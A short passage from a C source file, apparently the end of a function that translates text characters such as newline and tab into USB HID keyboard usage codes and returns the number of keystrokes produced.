            out_usage[n] = 0x28u; /* Enter */
            n++;
        } else if (text[i] == '\t') {
            out_mod[n] = 0u;
            out_usage[n] = 0x2Bu; /* Tab */
            n++;
        }
    }
    return n;
}
